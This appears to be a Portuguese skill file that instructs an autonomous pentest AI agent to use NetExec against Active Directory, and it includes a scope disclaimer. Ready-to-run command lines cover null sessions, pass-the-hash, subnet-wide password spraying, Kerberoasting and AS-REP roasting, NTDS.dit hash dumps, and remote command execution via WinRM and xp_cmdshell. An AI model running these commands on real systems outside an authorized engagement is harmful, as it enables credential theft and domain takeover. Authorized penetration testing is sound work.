---
name: netexec
description: "NetExec (nxc), sucessor do CrackMapExec: enum e exec em SMB/LDAP/WinRM/MSSQL. Use ao ver 445/139 (SMB), 389/88 (AD/LDAP/Kerberos), 5985 (WinRM) ou com credencial valida - valida creds, shares, usuarios, roasting, bloodhound e NTDS."
license: Apache-2.0
metadata:
  author: anubis
  category: lateral
---

# Playbook CLI do NetExec (nxc)

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Assim que o recon revelar qualquer um destes, carregue esta skill e use `nxc`:
- SMB aberto (445 ou 139),
- um controlador de dominio / AD (LDAP 389, Kerberos 88, Global Catalog 3268),
- WinRM (5985/5986) ou MSSQL (1433),
- ou quando conseguir uma credencial valida (usuario/senha ou hash NTLM).

E o primeiro passo de identidade: validar a credencial, cacar shares legiveis,
enumerar usuarios/politica de senha, roasting e mapear caminho de ataque. Para a
cadeia completa de AD (BloodHound, ADCS, coercao/relay, DCSync) veja tambem a skill
`active-directory`.

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``); o host
  precisa estar in-scope antes de qualquer comando.
- Alcance de rede ate o host/subnet/DC alvo (o sandbox padrao de alvo web pode nao
  ter rota ate a subnet interna; confirme a conectividade antes).
- `nxc` instalado no sandbox (vem na imagem). Confirme com `nxc --version`.

## Procedimento
Protocolos: `nxc smb|ldap|winrm|mssql|rdp|ftp|ssh <alvo> [opcoes]`.

Enumeracao sem credencial (SMB):
```
nxc smb <alvo>                       # info do host + status de SMB signing (via null)
nxc smb <alvo> -u '' -p ''           # null session
nxc smb <alvo> -u guest -p ''        # guest
nxc smb <alvo> --shares              # shares acessiveis por null/guest, quando permitido
```

Com credencial (usuario/senha OU hash NTLM):
```
nxc smb <alvo> -u <USER> -p <PASS>                  # valida a credencial (Pwn3d! = admin local)
nxc smb <alvo> -u <USER> -H <NTLM_HASH>             # pass-the-hash
nxc smb <alvo> -u <USER> -p <PASS> --shares         # shares legiveis/graváveis
nxc smb <alvo> -u <USER> -p <PASS> --users          # usuarios do dominio
nxc smb <alvo> -u <USER> -p <PASS> --pass-pol       # politica de senha (antes de brute/spray)
nxc smb <SUBNET> -u <USER> -p <PASS>                # valida/spraya a credencial na subnet inteira
```

AD via LDAP (contra o DC):
```
nxc ldap <DC> -u <USER> -p <PASS> --asreproast asrep.txt      # contas sem pre-auth
nxc ldap <DC> -u <USER> -p <PASS> --kerberoasting kerb.txt    # SPNs roastaveis
nxc ldap <DC> -u <USER> -p <PASS> --bloodhound --collection-method All --dns-server <DC_IP>
```

Com admin de dominio / local:
```
nxc smb <DC> -u <USER> -p <PASS> --ntds             # dump do NTDS.dit (hashes do dominio)
nxc winrm <alvo> -u <USER> -p <PASS> -x 'whoami /all'   # exec remota via WinRM
nxc mssql <alvo> -u <USER> -p <PASS>                # acesso MSSQL (e -M mssql_priv, xp_cmdshell)
```

Modulos (`-M`), muitos uteis:
```
nxc smb <alvo> -u <USER> -p <PASS> -M spider_plus   # varre shares e indexa arquivos
nxc smb <alvo> -u '' -p '' -M zerologon             # checa CVE-2020-1472 (so checa, nao explora as cegas)
nxc ldap <DC> -u <USER> -p <PASS> -M maq            # MachineAccountQuota
nxc --list-modules                                  # lista todos os modulos
```

Regras de uso:
- Comece por `--pass-pol` antes de qualquer spray para nao travar contas (lockout).
- Um alvo por vez no spray inicial; `Pwn3d!` indica admin naquele host.
- Spraye devagar e registre; credencial travada e ruido e risco pro engajamento.
- Hashes obtidos (`$krb5tgs$`/`$krb5asrep$`) vao para quebra offline (hashcat 13100/18200).

## Evidência a capturar
- Saida do `nxc` que prova o acesso: linha com `[+]`, `Pwn3d!`, lista de shares, os
  usuarios/politica, ou os hashes do `--ntds`/roasting.
- Host, protocolo, credencial usada (sem expor a senha em claro no relatorio) e
  timestamp; vincule ao finding no `exploration_graph`.

## Saída esperada
Credenciais validadas e seus privilegios, shares legiveis/graváveis, usuarios e
politica de senha, hashes roastaveis/NTDS e o proximo salto de lateral movement -
tudo registrado no grafo para o master encadear o ataque.
